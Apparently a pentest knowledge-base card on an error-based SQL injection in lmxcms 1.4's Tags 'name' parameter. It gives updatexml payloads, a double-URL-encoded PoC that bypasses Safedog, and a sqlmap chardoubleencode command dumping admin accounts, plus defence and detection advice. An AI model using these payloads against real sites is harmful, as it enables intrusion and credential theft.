---
id: web-generic-sqli-lmxcms-tags-name-error-double-urlencode-safedog
title: lmxcms 1.4 前台 Tags name 报错注入：updatexml 经页面回显，双重 URL 编码绕过安全狗后 sqlmap chardoubleencode 拖库
type: scenario
domain: web
path: web/generic/sqli
technique: lmxcms-tags-name-error-based-sqli-double-urlencode-waf-bypass
tags:
- php
- cms
- sqli
- error-based
- waf-bypass
- double-urlencode
- safedog
- sqlmap
- tamper
affected_versions: lmxcms 1.4
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1072
  verified_at: '2026-12-11T17:55:52+08:00'
  notes: 已对照全文与48张图片核对：注入点/updatexml报错回显(sql语句有误XPATH syntax error)/全字符双重URL编码与Burp两条URL-encode规则/limit 0-50爆破/chardoubleencode sqlmap拖库(图08)均与原文一致；affected_versions lmxcms 1.4 系原文明确标注且页面页脚为lmxcms 1.4；已修正PoC为全字符双重编码(原稿仅编码特殊字符与截图不符)；未复跑PoC
url: /docs/web/generic/sqli/web-generic-sqli-lmxcms-tags-name-error-double-urlencode-safedog/
draft: false
kb_aliases:
- lmxcms Tags 注入
- 梦想CMS 前台报错注入
- 双重 URL 编码绕安全狗
- chardoubleencode 绕过
- updatexml 报错注入
---

## 一句话结论

lmxcms 1.4 前台标签页 `index.php?m=Tags&name=` 的 `name` 参数被直接拼进 SQL，' 与查询结果可通过 `updatexml` 报错在 `sql语句有误XPATH syntax error: '...'` 页面回显；安全狗拦截单次编码的注入关键字，但把整个 payload 做两次 URL 编码（`%2527` 形态）后，WAF 解码一次看到的是 `%XX` 文本而应用层再解码还原出引号与函数名，即可完成报错注入，配合 sqlmap `chardoubleencode` tamper 拖出后台账号与密码哈希。

## 原理

- **注入点**：Tags（标签）列表按 `name` 查询数据库，`name` 未做参数化/转义直接进入 SQL 的字符串位置；提交 `1'and updatexml(0,concat(0x7e,user()),1)#` 时语句形如 `... name='1' and updatexml(...)#'`，`#` 注释掉尾部引号，`updatexml` 第二个参数不是合法 XPath 时 MySQL 抛出 XPATH 报错，报错内容（`user()`、`database()`、子查询结果）拼在错误串里。
- **回显**：应用的 `query()` 把 `mysql_error()` 原样输出到页面（`sql语句有误XPATH syntax error: '~lmxcms'`），因此无需盲注即可逐条读出表名、列名、账号与哈希。
- **为什么双重 URL 编码能过安全狗**：常规 WAF 对参数做一次 URL 解码后再按黑名单匹配 `'`、`and`、`updatexml` 等 token。攻击者把每个字符编码两次（`'`→`%2527`），WAF 解码一次只看到 `%27` 这类编码文本，匹配不到关键字而放行；PHP 侧收到参数后再解码一次，还原出 `'` 与函数名进入 SQL。若 WAF 或容器只解码固定次数、而应用仍会继续解码，就形成“编码层数差”绕过；WAF 不拦截时单次编码同样可用，双重编码是为绕过拦截。
- **自动化取数**：Burp Intruder 对注入位置应用两条 `URL-encode all characters` 规则（编码两次），把 `limit <n>,1` 的数字位设为 payload 0-50 枚举 `information_schema.tables` / `columns`；sqlmap 用 `-r` 载入同样的双重编码请求，`--tamper=chardoubleencode` 对每个字符再编码一次，`--technique=E` 限定报错注入，`-p name` 指定参数。

## 触发条件

- lmxcms 1.4（原文所指存在该前台报错注入的版本），Tags 页面可匿名访问。
- 目标前置安全狗类 WAF，对参数只解码一次并与黑名单匹配；若 WAF 规范化（反复解码到不动点）则不成立。
- 数据库账号有读取 `information_schema` 的权限（默认业务账号即可），页面回显数据库报错（非生产错误页）。
- 攻击者可发送原始 HTTP 请求以精确控制编码层数（Burp/sqlmap 请求文件）。

## 利用步骤

1. 基线探测：`GET /index.php/?m=Tags&name=1` 正常返回；`name=1%27` 触发 `sql语句有误` 说明参数进入 SQL 且报错回显。
2. 确认报错注入（单次编码被拦时改双重编码）：`name=1'and updatexml(0,concat(0x7e,user()),1)#`，页面出现 `XPATH syntax error: '~<user>'`；再换 `database()`、`version()`。
3. 枚举表：`... and updatexml(0,concat(0x7e,(select table_name from information_schema.tables where table_schema='lmxcms' limit 0,1)),1)#`，把 `limit` 第一个数字位用 Burp Intruder 0-50 爆破（payload 位置的两条 URL-encode 规则实现双重编码）。
4. 枚举列：对 `lmx_user` 用 `information_schema.columns` 同样爆破列名，取到账号/密码字段。
5. 取数据：`... and updatexml(0,concat(0x7e,(select name from lmx_user limit 0,1)),0)#` 读账号，密码字段读到 md5 哈希后离线破解或直接尝试弱口令登录后台。
6. 全自动替代：保存双重编码请求为 `1.txt`，执行 `python3 sqlmap.py -r 1.txt --batch --technique=E -v3 --tamper=chardoubleencode -p name -D lmxcms -T lmx_user --dump`。

## PoC

```http
GET /index.php/?m=Tags&name=%2531%2527%2561%256e%2564%2520%2575%2570%2564%2561%2574%2565%2578%256d%256c%2528%2530%252c%2563%256f%256e%2563%2561%2574%2528%2530%2578%2537%2565%252c%2575%2573%2565%2572%2528%2529%252c%2531%2529%2523 HTTP/1.1
Host: target
Connection: close
```

页面回显 `sql语句有误XPATH syntax error: '~root@localhost'`。注意必须把整个 payload 的每个字符（含数字与关键字字母）都编码两次：一次解码后是 `%31%27%61...` 形态的 `%XX` 文本，WAF 黑名单匹配不到 `'`/`and`/`updatexml`，应用侧再解码一次才还原出 `1'and updatexml(0,concat(0x7e,user()),1)#`；只双重编码引号等特殊字符、关键字仍为明文则会被 WAF 拦截。将 `user()` 替换为 `database()`、或替换为 `(select table_name from information_schema.tables where table_schema='lmxcms' limit 0,1)` 即可逐条取数。

## 变体与关联

- 同一 CMS 的其他注入点已有独立覆盖：前台搜索 `remen` 数字型布尔盲注、前台留言 INSERT 列名注入、后台采集节点 INSERT 值报错注入——本卡是前台 Tags `name` 的值报错注入，注入位置与回显方式不同。
- 与“双层 WAF 删空 `%XX` token 拆分关键字”的双重编码绕过不同：那种场景依赖本地层把 `%XX` 序列删空后关键字被还原；本场景是纯粹的解码层数差（WAF 解一次、应用解两次），不需要 token 删除。
- 双重编码思路可平移：任何“WAF 解码次数固定、后端框架继续解码”的 PHP/Java 参数解析链都可尝试 `%25XX` 形态；sqli-labs 类环境配合 `chardoubleencode` 可直接验证 tamper 行为。
- 拿到的后台账号可继续复用同 CMS 的后台模板编辑任意文件写入能力 getshell（该手法已有独立卡片覆盖，不在本卡展开）。

## 检测与防御

- 代码层：所有数据库访问使用参数化查询/预处理；拼接处至少 `intval`/`addslashes` 并对 `information_schema`、`updatexml`、`extractvalue` 等做审计。
- WAF 层：对参数反复解码直到不再变化（不动点）再做黑名单/语义匹配，识别双重、三重 URL 编码；对 `%25` 递归编码请求直接告警。
- 关闭生产环境 SQL 报错回显（display_errors=Off、统一错误页），避免报错注入 oracle。
- 数据库最小权限：业务账号不授予 `information_schema` 之外的元数据访问，限制跨库查询；后台弱口令排查（本例哈希对应弱口令可登录）。
- 日志侧：监控 Tags 参数中出现 `updatexml`/`extractvalue`/`information_schema` 的重叠编码请求与同一 IP 的 `limit` 数字递增爆破模式。
